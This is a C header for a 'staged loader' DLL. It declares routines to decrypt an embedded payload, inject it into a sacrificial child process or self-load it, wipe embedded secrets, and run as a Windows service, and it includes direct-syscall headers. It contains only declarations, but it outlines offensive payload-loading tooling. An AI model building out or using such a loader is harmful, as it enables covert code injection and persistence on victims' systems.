#ifndef STAGED_LOADER_INTERNAL_H
#define STAGED_LOADER_INTERNAL_H

/*
 * loader_internal.h — private interface shared by loader.c, loader_inject.c,
 * and loader_service.c inside the staged loader DLL.
 */

#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
#ifndef WINVER
#define WINVER 0x0601
#endif
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif
#include <windows.h>
#include <winsock2.h>
#include <winsvc.h>

#include <stdlib.h>
#include <string.h>

#include "api.h"
#include "config.h"
#include "ntsys.h"
#include "pico_container.h"
#include "stage_abi.h"
#include "util/rc4.h"
#include "wide.h"
#include "winapi.h"

#if defined(NTSYS_SMW)
#include "smw/smw.h"
#endif

/* How long to keep watching the child after resume before declaring the
 * injection successful (the blob must survive startup, not crash). build.sh
 * bakes --verify-ms into config.h; the value below is the hand-build default.
 */
#ifndef INJECT_VERIFY_MS
#define INJECT_VERIFY_MS 5000
#endif

/* When set, the sacrificial process is created as a debuggee and the loader
 * doubles as its debugger: the first exception (code, fault address, access
 * type) and the exit code are reported before the child is let go. This is
 * how an early crash in a short-lived sacrificial is caught when it cannot be
 * attached to in time. build.sh enables it with --debug-child. */
#ifndef INJECT_DEBUG_CHILD
#define INJECT_DEBUG_CHILD 0
#endif

/* Release builds have no console logging and therefore no stdio or wide
 * formatting dependency. */
#define LOG(...) ((void)0)
#define wprint(...) ((void)0)

extern wchar_t g_service_name[MAX_PATH];
#if !defined(SELF_LOAD) || !defined(STAGED_LOADER_NO_SERVICE)
extern HANDLE g_stop_event;
#endif
#ifndef SELF_LOAD
extern HANDLE g_child;
#endif

/* loader.c */
void wipe_embedded_secrets(void);
void free_payload(unsigned char *payload, size_t payload_len);
int decrypt_payload(unsigned char **payload, size_t *payload_len);
#ifdef SELF_LOAD
int self_load(const unsigned char *payload, size_t payload_len);
#endif

/* loader_inject.c */
#ifndef SELF_LOAD
DWORD do_inject(const unsigned char *payload, size_t payload_len);
#endif

/* loader_service.c */
#ifndef STAGED_LOADER_NO_SERVICE
VOID WINAPI service_main(DWORD argc, LPWSTR *argv);
int service_install(void);
int service_uninstall(void);
int service_start_stop(int start);
#endif
void print_usage(void);

#endif /* STAGED_LOADER_INTERNAL_H */
